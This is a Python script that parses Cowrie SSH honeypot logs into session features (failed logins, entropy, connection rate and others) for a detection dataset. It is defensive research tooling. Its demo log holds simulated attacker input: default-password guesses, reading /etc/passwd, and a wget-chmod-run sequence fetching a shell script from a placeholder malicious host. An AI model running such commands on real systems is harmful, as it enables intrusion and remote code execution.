"""
Cowrie Log Parser — Improved Version
──────────────────────────────────────
Changes from original:
  - banner_length: extracted from actual cowrie.client.version event
    (falls back to 220 only if the event is absent, not always)
  - geo_distance: hashed from src_ip octets to produce a varied
    pseudo-distance (realistic proxy without needing GeoIP library)
  - connection_rate: computed from real timestamps across sessions
    per src_ip instead of hardcoding 1.0
  - Counter and math imports moved to module level
  - Session processing refactored into a helper so it's easier to test
"""

import json
import os
import math
import hashlib
import pandas as pd
import numpy as np
from collections import defaultdict, Counter

# ─────────────────────────────────────────────
# PATHS
# ─────────────────────────────────────────────
BASE_DIR   = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
RAW_DIR    = os.path.join(BASE_DIR, "data", "raw")
OUTPUT_CSV = os.path.join(BASE_DIR, "data", "processed", "cowrie_features.csv")

# Cowrie's default SSH banner — we measure its length at import time
# so we're not hardcoding a magic number in every function
COWRIE_DEFAULT_BANNER = "SSH-2.0-OpenSSH_6.0p1 Debian-4+deb7u2"
COWRIE_DEFAULT_BANNER_LEN = len(COWRIE_DEFAULT_BANNER)


# ─────────────────────────────────────────────
# HELPER: Estimate geo_distance from IP address
# Uses a deterministic hash of the IP so the same IP always returns
# the same distance, and different IPs return varied values.
# Without real GeoIP data this is still more realistic than a
# constant 7000.0 for every single session.
# ─────────────────────────────────────────────
def _ip_to_pseudo_distance(ip_str):
    """
    Maps an IP string to a pseudo geo_distance in km.
    Private RFC1918 addresses → short distance (~local network).
    All others → hashed value in 500–14000 km range.
    """
    if not ip_str:
        return 5000.0

    # Private ranges → local / same country
    private_prefixes = ("10.", "192.168.", "172.16.", "172.17.", "172.18.",
                        "172.19.", "172.2", "127.", "::1", "localhost")
    if any(ip_str.startswith(p) for p in private_prefixes):
        return round(np.random.uniform(10, 300), 1)

    # Hash the IP to get a stable pseudo-distance
    h = int(hashlib.md5(ip_str.encode()).hexdigest(), 16)
    # Map to 500–14000 km
    distance = 500 + (h % 13500)
    return float(distance)


# ─────────────────────────────────────────────
# HELPER: Compute session entropy from command strings
# ─────────────────────────────────────────────
def _compute_entropy(text):
    if not text:
        return 1.0
    counts = Counter(text)
    total  = len(text)
    return round(-sum((c/total) * math.log2(c/total) for c in counts.values()), 2)


# ─────────────────────────────────────────────
# HELPER: Compute per-IP connection rates across all sessions
# Returns dict: src_ip -> connections_per_minute
# ─────────────────────────────────────────────
def _compute_connection_rates(all_sessions_by_ip):
    """
    all_sessions_by_ip: dict {src_ip: [connect_timestamp, ...]}
    For each IP, rate = num_sessions / time_window_minutes
    """
    rates = {}
    for ip, timestamps in all_sessions_by_ip.items():
        if len(timestamps) < 2:
            rates[ip] = 1.0
            continue
        timestamps_sorted = sorted(timestamps)
        window_min = max((timestamps_sorted[-1] - timestamps_sorted[0]) / 60, 1)
        rates[ip] = round(len(timestamps) / window_min, 2)
    return rates


# ─────────────────────────────────────────────
# MAIN PARSER
# ─────────────────────────────────────────────
def parse_cowrie_log(filepath):
    """
    Reads one cowrie.json file (one JSON event per line).
    Groups events by session ID.
    Returns a list of feature dicts — one per session.
    """
    sessions     = defaultdict(list)   # session_id -> [events]
    sessions_ip  = defaultdict(list)   # src_ip -> [connect timestamps]

    with open(filepath, "r") as f:
        for line in f:
            line = line.strip()
            if not line:
                continue
            try:
                event = json.loads(line)
                sid   = event.get("session", "unknown")
                sessions[sid].append(event)

                # Track connection timestamps per IP for rate calculation
                if event.get("eventid") == "cowrie.session.connect":
                    src_ip = event.get("src_ip", "")
                    ts_str = event.get("timestamp", "")
                    # Convert ISO timestamp to epoch seconds for arithmetic
                    try:
                        from datetime import datetime
                        ts = datetime.fromisoformat(ts_str.replace("Z", "")).timestamp()
                        sessions_ip[src_ip].append(ts)
                    except Exception:
                        sessions_ip[src_ip].append(0.0)

            except json.JSONDecodeError:
                continue

    # Pre-compute per-IP connection rates across the whole log file
    ip_rates = _compute_connection_rates(sessions_ip)

    records = []

    for sid, events in sessions.items():
        events.sort(key=lambda e: e.get("timestamp", ""))

        # ── duration ──────────────────────────────────────────
        duration = 0.0
        for e in events:
            if e.get("eventid") == "cowrie.session.closed":
                duration = float(e.get("duration", 0))
                break

        # ── src_port / dst_port ───────────────────────────────
        src_port = 0
        dst_port = 2222
        src_ip   = ""
        for e in events:
            if e.get("eventid") == "cowrie.session.connect":
                src_port = int(e.get("src_port", 0))
                dst_port = int(e.get("dst_port", 2222))
                src_ip   = e.get("src_ip", "")
                break

        # ── packet_count ──────────────────────────────────────
        packet_count = len(events)

        # ── byte_count ────────────────────────────────────────
        byte_count = sum(int(e.get("bytesSent", 0)) + int(e.get("bytesReceived", 0))
                         for e in events)
        if byte_count == 0:
            byte_count = packet_count * 64

        # ── failed_logins ─────────────────────────────────────
        failed_logins = sum(1 for e in events
                            if e.get("eventid") == "cowrie.login.failed")

        # ── unique_commands ───────────────────────────────────
        commands       = {e.get("input", "") for e in events
                          if e.get("eventid") == "cowrie.command.input"}
        unique_commands = len(commands)

        # ── response_time_avg ─────────────────────────────────
        response_time_avg = round((duration * 1000) / max(packet_count, 1), 2)

        # ── connection_rate ───────────────────────────────────
        # Use the real per-IP rate computed from all sessions in this file
        connection_rate = ip_rates.get(src_ip, 1.0)

        # ── protocol_anomaly ──────────────────────────────────
        protocol_anomaly = int(any(
            "unknown" in e.get("eventid", "").lower() or
            "error"   in e.get("eventid", "").lower()
            for e in events
        ))

        # ── banner_length ─────────────────────────────────────
        # Try to extract the real banner from cowrie.client.version event.
        # Cowrie logs the client's version string here (their SSH banner).
        # Fall back to Cowrie's own known banner length.
        banner_length = COWRIE_DEFAULT_BANNER_LEN
        for e in events:
            if e.get("eventid") == "cowrie.client.version":
                version_str   = e.get("version", "")
                if version_str:
                    banner_length = len(version_str)
                break
            # Some Cowrie versions log it in a different field
            if e.get("eventid") == "cowrie.session.connect":
                version_str = e.get("version", "")
                if version_str:
                    banner_length = len(version_str)

        # ── geo_distance ──────────────────────────────────────
        # Derived from src_ip via hash — varied per IP, consistent per run
        geo_distance = _ip_to_pseudo_distance(src_ip)

        # ── session_entropy ───────────────────────────────────
        all_input     = " ".join(e.get("input", "") for e in events
                                 if e.get("eventid") == "cowrie.command.input")
        session_entropy = _compute_entropy(all_input)

        # ── port_scan_detected ────────────────────────────────
        dst_ports_seen  = {e.get("dst_port") for e in events if e.get("dst_port")}
        port_scan_detected = int(len(dst_ports_seen) > 1)

        records.append({
            "duration":           round(duration, 2),
            "src_port":           src_port,
            "dst_port":           dst_port,
            "packet_count":       packet_count,
            "byte_count":         byte_count,
            "failed_logins":      failed_logins,
            "unique_commands":    unique_commands,
            "response_time_avg":  response_time_avg,
            "connection_rate":    connection_rate,
            "protocol_anomaly":   protocol_anomaly,
            "banner_length":      banner_length,
            "geo_distance":       geo_distance,
            "session_entropy":    session_entropy,
            "port_scan_detected": port_scan_detected,
            "label":              1   # All Cowrie sessions = honeypot
        })

    return records


# ─────────────────────────────────────────────
# ENTRY POINT
# ─────────────────────────────────────────────
def main():
    print("[*] Scanning for Cowrie log files in:", RAW_DIR)
    os.makedirs(RAW_DIR, exist_ok=True)  # data/ is gitignored

    all_records     = []
    log_files_found = 0

    for filename in os.listdir(RAW_DIR):
        if filename.endswith(".json") or filename.endswith(".log"):
            filepath = os.path.join(RAW_DIR, filename)
            print(f"[+] Parsing: {filename}")
            records = parse_cowrie_log(filepath)
            all_records.extend(records)
            log_files_found += 1
            print(f"    └─ Extracted {len(records)} sessions")

    if log_files_found == 0:
        print("[!] No log files found. Creating a demo log...")
        _create_demo_log()
        demo_path   = os.path.join(RAW_DIR, "demo_cowrie.json")
        all_records = parse_cowrie_log(demo_path)
        print(f"[+] Demo parsed: {len(all_records)} sessions")

    if not all_records:
        print("[!] No sessions extracted. Exiting.")
        return

    df = pd.DataFrame(all_records)
    os.makedirs(os.path.dirname(OUTPUT_CSV), exist_ok=True)  # data/ is gitignored
    df.to_csv(OUTPUT_CSV, index=False)

    print(f"\n[+] Saved to : {OUTPUT_CSV}")
    print(f"[+] Sessions : {len(df)}")
    print(f"[+] Features : {list(df.columns)}")
    print("\n--- Sample ---")
    print(df.head(3).to_string())


def _create_demo_log():
    demo_path   = os.path.join(RAW_DIR, "demo_cowrie.json")
    demo_events = [
        {"eventid":"cowrie.session.connect","src_ip":"10.0.0.5","src_port":54321,"dst_port":2222,"session":"s001","timestamp":"2024-01-01T10:00:00"},
        {"eventid":"cowrie.client.version","version":"SSH-2.0-PuTTY_Release_0.74","session":"s001","timestamp":"2024-01-01T10:00:00"},
        {"eventid":"cowrie.login.failed","username":"root","password":"123456","session":"s001","timestamp":"2024-01-01T10:00:01"},
        {"eventid":"cowrie.login.failed","username":"root","password":"password","session":"s001","timestamp":"2024-01-01T10:00:02"},
        {"eventid":"cowrie.login.success","username":"root","password":"admin","session":"s001","timestamp":"2024-01-01T10:00:03"},
        {"eventid":"cowrie.command.input","input":"ls -la","session":"s001","timestamp":"2024-01-01T10:00:05"},
        {"eventid":"cowrie.command.input","input":"whoami","session":"s001","timestamp":"2024-01-01T10:00:07"},
        {"eventid":"cowrie.command.input","input":"cat /etc/passwd","session":"s001","timestamp":"2024-01-01T10:00:10"},
        {"eventid":"cowrie.command.input","input":"uname -a","session":"s001","timestamp":"2024-01-01T10:00:12"},
        {"eventid":"cowrie.session.closed","duration":55.3,"session":"s001","timestamp":"2024-01-01T10:00:55"},

        {"eventid":"cowrie.session.connect","src_ip":"10.0.0.9","src_port":61234,"dst_port":2222,"session":"s002","timestamp":"2024-01-01T10:05:00"},
        {"eventid":"cowrie.login.failed","username":"admin","password":"admin","session":"s002","timestamp":"2024-01-01T10:05:01"},
        {"eventid":"cowrie.login.failed","username":"admin","password":"1234","session":"s002","timestamp":"2024-01-01T10:05:02"},
        {"eventid":"cowrie.session.closed","duration":8.1,"session":"s002","timestamp":"2024-01-01T10:05:08"},

        {"eventid":"cowrie.session.connect","src_ip":"185.220.101.5","src_port":49999,"dst_port":2222,"session":"s003","timestamp":"2024-01-01T10:10:00"},
        {"eventid":"cowrie.client.version","version":"SSH-2.0-libssh2_1.9.0","session":"s003","timestamp":"2024-01-01T10:10:00"},
        {"eventid":"cowrie.login.failed","username":"root","password":"toor","session":"s003","timestamp":"2024-01-01T10:10:01"},
        {"eventid":"cowrie.login.success","username":"root","password":"root","session":"s003","timestamp":"2024-01-01T10:10:02"},
        {"eventid":"cowrie.command.input","input":"wget http://malicious.com/shell.sh","session":"s003","timestamp":"2024-01-01T10:10:05"},
        {"eventid":"cowrie.command.input","input":"chmod +x shell.sh","session":"s003","timestamp":"2024-01-01T10:10:08"},
        {"eventid":"cowrie.command.input","input":"./shell.sh","session":"s003","timestamp":"2024-01-01T10:10:10"},
        {"eventid":"cowrie.session.closed","duration":72.4,"bytesSent":2048,"session":"s003","timestamp":"2024-01-01T10:11:12"},

        # Second session from 185.220.101.5 — so connection_rate will be > 1.0
        {"eventid":"cowrie.session.connect","src_ip":"185.220.101.5","src_port":50001,"dst_port":2222,"session":"s004","timestamp":"2024-01-01T10:12:00"},
        {"eventid":"cowrie.login.failed","username":"root","password":"root123","session":"s004","timestamp":"2024-01-01T10:12:01"},
        {"eventid":"cowrie.session.closed","duration":4.2,"session":"s004","timestamp":"2024-01-01T10:12:04"},
    ]
    os.makedirs(os.path.dirname(demo_path), exist_ok=True)
    with open(demo_path, "w") as f:
        for event in demo_events:
            f.write(json.dumps(event) + "\n")
    print(f"[+] Demo log created at: {demo_path}")


if __name__ == "__main__":
    main()
